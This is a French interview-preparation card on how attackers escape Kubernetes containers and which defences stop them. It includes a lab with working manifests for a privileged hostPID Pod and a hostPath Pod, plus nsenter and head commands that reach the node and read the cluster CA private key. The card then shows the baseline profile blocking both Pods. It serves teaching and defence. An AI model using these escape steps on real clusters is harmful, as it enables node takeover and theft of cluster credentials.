---
id: sec-evasion-conteneur
titre: "Comment un attaquant sort-il d'un conteneur, et quelles défenses l'en empêchent ?"
niveau: 4
tags: [evasion, privileged, runtimeclass, defense]
verifie: cluster
---

## Ce que l'intervieweur cherche

Le jury veut savoir si tu raisonnes en attaquant pour concevoir la défense. Il attend que
tu sépares l'évasion offerte par une mauvaise configuration de celle qui exploite une
faille, parce que les parades diffèrent. La réponse qui l'inquiète est « un conteneur est
une frontière de sécurité », ou une liste d'outils sans le scénario qu'ils bloquent.

## Réponse en 30 secondes

Il y a deux familles d'évasion. La première ne demande aucune faille : le Pod a reçu les
clés du nœud dans son manifeste. Avec `privileged` et `hostPID`, une seule commande
`nsenter` donne un shell root sur le nœud ; avec un `hostPath` sur la racine, le Pod lit
les clés du cluster. La défense est à l'admission : le profil `baseline` refuse ces
champs, et je limite qui peut créer des Pods. La seconde famille exploite une faille du
noyau ou du runtime, que tous les conteneurs du nœud partagent. Là, je réduis la surface :
pas de root, capabilities retirées, seccomp, user namespaces, nœuds à jour. Pour du code
que je ne maîtrise pas, j'ajoute un sandbox choisi par RuntimeClass, gVisor ou Kata
Containers. Enfin je limite ce qu'un nœud contient.

## Comprendre

Sur un cluster jetable, deux Pods d'apparence banale tournent dans le namespace
`demo-sec-evasion`. Le premier, `evade`, demande `privileged: true` et `hostPID: true`.
Depuis son conteneur, la commande `nsenter -t 1` entre dans les namespaces du processus
numéro 1 du nœud : `hostname` répond alors `kb-sec-control-plane`, et `crictl` liste les
conteneurs de la machine. Le second, `lecteur`, n'a aucun privilège, seulement un volume
`hostPath` sur `/` en lecture seule. Il affiche la première ligne de la clé privée de
l'autorité de certification du cluster. Aucun des deux n'a exploité quoi que ce soit.

```diagram
type: blocks
caption: Trois barrières séparent le code de l'attaquant du nœud. La première arrête les évasions par configuration, les deux autres celles qui passent par une faille.
nodes:
  - {id: att, label: code de l'attaquant, sub: "dans un conteneur", at: [1, 1], style: ext}
  - {id: adm, label: admission, sub: "refuse privileged et host*", at: [2, 1], style: accent}
  - {id: pod, label: réglages du Pod, sub: "non root, seccomp, userns", at: [3, 1]}
  - {id: sandbox, label: sandbox, sub: "RuntimeClass : gVisor, Kata", at: [4, 1]}
  - {id: noeud, label: nœud, sub: "kubelet, Secrets, clés", at: [4, 2], style: store}
edges:
  - att -> adm: demande un Pod
  - adm -> pod: Pod admis
  - pod -> sandbox: faille exploitée
  - sandbox -> noeud: sandbox franchi
```

La première famille est une évasion par configuration. Un conteneur n'est qu'un processus
du nœud, isolé par des namespaces et bridé par ses capabilities. `privileged` lui rend
toutes les capabilities et l'accès aux périphériques. `hostPID` lui montre les processus
de la machine, dont le numéro 1. Réunis, ils permettent de rejoindre les namespaces de ce
processus, et il ne reste aucune cloison. `hostPath` suit un autre chemin : la
documentation prévient qu'il expose les identifiants du kubelet et le socket du container
runtime, et qu'un montage en lecture seule suffit. La conséquence dépasse le nœud. Sur un
nœud du control plane, la clé de l'autorité permet de fabriquer un certificat pour
n'importe quelle identité.

Cette famille se ferme à l'admission, parce que tout est écrit dans le manifeste. Le
profil `baseline` de Pod Security Admission refuse `privileged`, les namespaces de l'hôte
et `hostPath` : dans l'expérience, les deux Pods sont rejetés dès que le namespace porte
le label. Il faut en tirer la leçon côté RBAC. Sur un namespace sans profil, le droit de
créer un Pod vaut le droit d'être root sur un nœud.

La seconde famille est une évasion par vulnérabilité. Tous les conteneurs d'un nœud
partagent le même noyau, et passent par le même runtime. Une faille dans l'un ou l'autre
peut faire sortir un conteneur parfaitement configuré : la documentation cite
CVE-2019-5736, dans le runtime `runc`, et CVE-2022-0185, dans le noyau. Aucune règle
d'admission ne corrige une faille. Tu peux en revanche la rendre inatteignable ou moins
rentable. Un profil seccomp retire des appels système, donc du code du noyau exposé.
L'absence de root et de capabilities prive l'attaquant de prérequis fréquents. Un user
namespace fait qu'un root évadé n'est qu'un utilisateur ordinaire sur le nœud.

La dernière barrière change la frontière elle-même. Un sandbox exécute le Pod dans un
environnement séparé : un noyau en espace utilisateur, comme gVisor, ou une machine
virtuelle, comme Kata Containers. L'objet RuntimeClass, stable depuis la
version 1.20, permet de choisir ce runtime Pod par Pod, avec le champ `runtimeClassName`.
Son `handler` désigne une configuration du container runtime installée sur les nœuds. Le
coût est un surcroît de ressources et des incompatibilités, donc on le réserve aux
charges qui exécutent du code non fiable.

## Vérifie-le toi-même

Ces Pods prennent le contrôle du nœud : fais l'expérience sur le cluster jetable
`kb-sec`, créé comme dans [[sec-capabilities-host]], et nulle part ailleurs. Écris les
deux Pods dans un fichier, puis crée-les.

```bash
kubectl create namespace demo-sec-evasion
cat > evasion.yaml <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: evade
spec:
  hostPID: true
  containers:
  - name: app
    image: registry.k8s.io/e2e-test-images/agnhost:2.53
    args: ["pause"]
    securityContext:
      privileged: true
---
apiVersion: v1
kind: Pod
metadata:
  name: lecteur
spec:
  containers:
  - name: app
    image: registry.k8s.io/e2e-test-images/agnhost:2.53
    args: ["pause"]
    volumeMounts:
    - name: racine
      mountPath: /noeud
      readOnly: true
  volumes:
  - name: racine
    hostPath:
      path: /
EOF
kubectl apply -n demo-sec-evasion -f evasion.yaml
kubectl -n demo-sec-evasion wait --for=condition=Ready pod --all --timeout=60s
```

- `cat > evasion.yaml <<'EOF'` : écrit dans le fichier le texte placé entre les deux `EOF`.
- `-n demo-sec-evasion` : le namespace de travail.
- `-f evasion.yaml` : lit les manifestes dans ce fichier.
- `--for=condition=Ready` : attend que les Pods soient prêts ; `--all` les vise tous ;
  `--timeout=60s` abandonne au bout d'une minute.

Prédis ce que répond `hostname` dans le Pod `evade`, une fois passé par `nsenter`.

```bash
kubectl -n demo-sec-evasion exec evade -- nsenter -t 1 -m -u -n -i -- hostname
kubectl -n demo-sec-evasion exec evade -- nsenter -t 1 -m -u -n -i -- crictl ps --name kube-apiserver
kubectl -n demo-sec-evasion exec evade -- nsenter -t 1 -m -u -n -i -- head -1 /etc/kubernetes/pki/ca.key
```

- `exec evade --` : exécute la commande qui suit dans le conteneur du Pod.
- `nsenter -t 1` : entre dans les namespaces du processus numéro 1, celui du nœud grâce
  à `hostPID`.
- `-m -u -n -i` : les namespaces rejoints, soit les montages, le nom d'hôte, le réseau et
  les communications entre processus.
- `--` : ce qui suit est la commande lancée dans ces namespaces.
- `crictl ps --name kube-apiserver` : demande au container runtime du nœud la liste des
  conteneurs de ce nom.
- `head -1` : n'affiche que la première ligne du fichier.

```console
kb-sec-control-plane
CONTAINER           IMAGE               CREATED             STATE               NAME                ATTEMPT             POD ID              POD                                   NAMESPACE
1edfd4818c52f       bec5f0e1e2eeb       2 minutes ago       Running             kube-apiserver      0                   0af0796b00c4b       kube-apiserver-kb-sec-control-plane   kube-system
-----BEGIN RSA PRIVATE KEY-----
```

Le Pod pilote le container runtime du nœud et lit la clé de l'autorité du cluster. Le Pod
`lecteur` n'a ni privilège ni namespace de l'hôte. Vérifie ses capabilities, puis lis le
même fichier.

```bash
kubectl -n demo-sec-evasion exec lecteur -- grep CapEff /proc/self/status
kubectl -n demo-sec-evasion exec lecteur -- head -1 /noeud/etc/kubernetes/pki/ca.key
```

- `grep CapEff /proc/self/status` : affiche le masque des capabilities effectives.

```console
CapEff:	00000000a80425fb
-----BEGIN RSA PRIVATE KEY-----
```

Les capabilities sont celles d'un conteneur ordinaire, et la clé est lue quand même.
Supprime les deux Pods, pose le profil `baseline` sur le namespace, et recrée-les.

```bash
kubectl -n demo-sec-evasion delete pod evade lecteur --now
kubectl label namespace demo-sec-evasion pod-security.kubernetes.io/enforce=baseline
kubectl apply -n demo-sec-evasion -f evasion.yaml
```

- `--now` : supprime sans délai de grâce.
- `pod-security.kubernetes.io/enforce=baseline` : fait rejeter les Pods hors du profil
  `baseline` dans ce namespace.

```console
pod "evade" deleted from demo-sec-evasion namespace
pod "lecteur" deleted from demo-sec-evasion namespace
namespace/demo-sec-evasion labeled
Error from server (Forbidden): error when creating "evasion.yaml": pods "evade" is forbidden: violates PodSecurity "baseline:latest": host namespaces (hostPID=true), privileged (container "app" must not set securityContext.privileged=true)
Error from server (Forbidden): error when creating "evasion.yaml": pods "lecteur" is forbidden: violates PodSecurity "baseline:latest": hostPath volumes (volume "racine")
```

Un label a fermé les deux portes. Supprime le cluster.

```bash
kind delete cluster --name kb-sec
```

- `--name kb-sec` : le nom du cluster jetable à supprimer.

## Idée reçue

« Sans `privileged`, un Pod ne peut pas atteindre le nœud. » Le Pod `lecteur` le dément :
aucune capability de plus qu'un conteneur ordinaire, et la clé privée de l'autorité du
cluster à l'écran. Un `hostPath` trop large, ou le socket du container runtime monté dans
un Pod, donnent le nœud sans le mot `privileged`. Une revue de sécurité cherche donc tous
les champs que `baseline` interdit, pas un seul.

## Relances probables

- **Qui peut créer ces Pods sur ton cluster ?** Tout compte qui a le droit de créer des
  Pods, ou un objet qui en crée, dans un namespace sans profil Pod Security. C'est une
  des escalades décrites dans [[acc-escalade-rbac]], et la raison de poser `baseline`
  partout, comme le montre [[sec-pod-security-admission]].
- **Une fois root sur le nœud, que peut l'attaquant sur le reste du cluster ?** Il lit
  les Secrets et les jetons des Pods de ce nœud, et emprunte l'identité du kubelet, que
  l'API server borne. Le détail est dans [[acc-noeud-compromis]].
- **Que change un user namespace dans le scénario du Pod `lecteur` ?** Root dans le
  conteneur devient un utilisateur sans privilège sur le nœud. D'après la documentation,
  son identité ne correspond alors plus au propriétaire des fichiers de l'hôte. Le
  mécanisme est dans [[sec-user-namespaces]].
- **Comment détecter une tentative ?** La création d'un Pod privilégié laisse une trace
  dans le journal d'audit de l'API server, avec le compte qui l'a demandée. Sa
  configuration est décrite dans [[acc-audit]].

## Ce qui distingue une réponse senior

Une réponse senior classe les défenses par coût et par rendement. Poser `baseline` sur
tous les namespaces ne coûte presque rien et ferme la famille la plus simple à
exploiter, celle des Pods trop puissants. Le durcissement des Pods demande du travail aux
équipes, et se négocie. Un sandbox coûte des ressources et de la compatibilité, donc il se réserve aux
charges qui exécutent du code tiers, sur des nœuds dédiés. Elle ajoute que l'évasion
n'est jamais exclue, et raisonne alors en rayon d'action : ne pas mélanger sur un même
nœud des charges de sensibilités différentes, garder le control plane hors de portée des
Pods ordinaires, ne monter que les Secrets nécessaires. Elle sait enfin que les Pods
système légitimement privilégiés, plugin réseau ou agents de stockage, sont eux-mêmes une
cible, et que leurs namespaces méritent les droits RBAC les plus serrés du cluster.

## Sources

- #link https://kubernetes.io/docs/concepts/security/linux-kernel-security-constraints/#privileged-containers — Linux kernel security constraints for Pods and containers, section « Privileged containers » : un conteneur privilégié reçoit toutes les capabilities et lève seccomp, AppArmor et SELinux ; la note qui suit le tableau « Summary of features » de la même page cite CVE-2019-5736, que SELinux aide à atténuer.
- #link https://kubernetes.io/docs/reference/storage/volume-types/#hostpath — Volume Types, section « hostPath » : l'accès au système de fichiers du nœud expose les identifiants du kubelet et le socket du runtime, utilisables pour une évasion, y compris en lecture seule.
- #link https://kubernetes.io/docs/concepts/security/pod-security-standards/#baseline — Pod Security Standards, profil Baseline : interdiction de `privileged`, des namespaces de l'hôte et des volumes `hostPath`.
- #link https://kubernetes.io/docs/concepts/security/multi-tenancy/#sandboxing-containers — Multi-tenancy, section « Sandboxing containers » : les conteneurs partagent le noyau du nœud ; un sandbox, machine virtuelle ou noyau en espace utilisateur, protège l'hôte des évasions.
- #link https://kubernetes.io/docs/concepts/containers/runtime-class/ — Runtime Class : fonctionnalité stable depuis la v1.20, champs `handler` et `runtimeClassName`, arbitrage entre isolation et surcoût.
- #link https://kubernetes.io/docs/concepts/security/application-security-checklist/#runtime-classes — Application Security Checklist, section « Runtime classes » : gVisor pour l'émulation du noyau, Kata Containers pour l'isolation par virtualisation.
- #link https://kubernetes.io/docs/concepts/security/linux-kernel-security-constraints/#summary — Linux kernel security constraints, tableau « Summary of features » : seccomp rend inexploitable une faille logée dans un appel système refusé, avec l'exemple de CVE-2022-0185.
- #link https://kubernetes.io/docs/concepts/workloads/pods/user-namespaces/#pods-and-userns — User Namespaces : avec un user namespace, un conteneur root qui s'évade n'a pas les privilèges de root sur le nœud.
- #link https://kubernetes.io/docs/concepts/security/rbac-good-practices/#workload-creation — Role Based Access Control Good Practices, section « Workload creation » : le droit de créer des Pods dans un namespace donne accès à bien d'autres ressources, et des Pods privilégiés permettent d'atteindre le nœud.
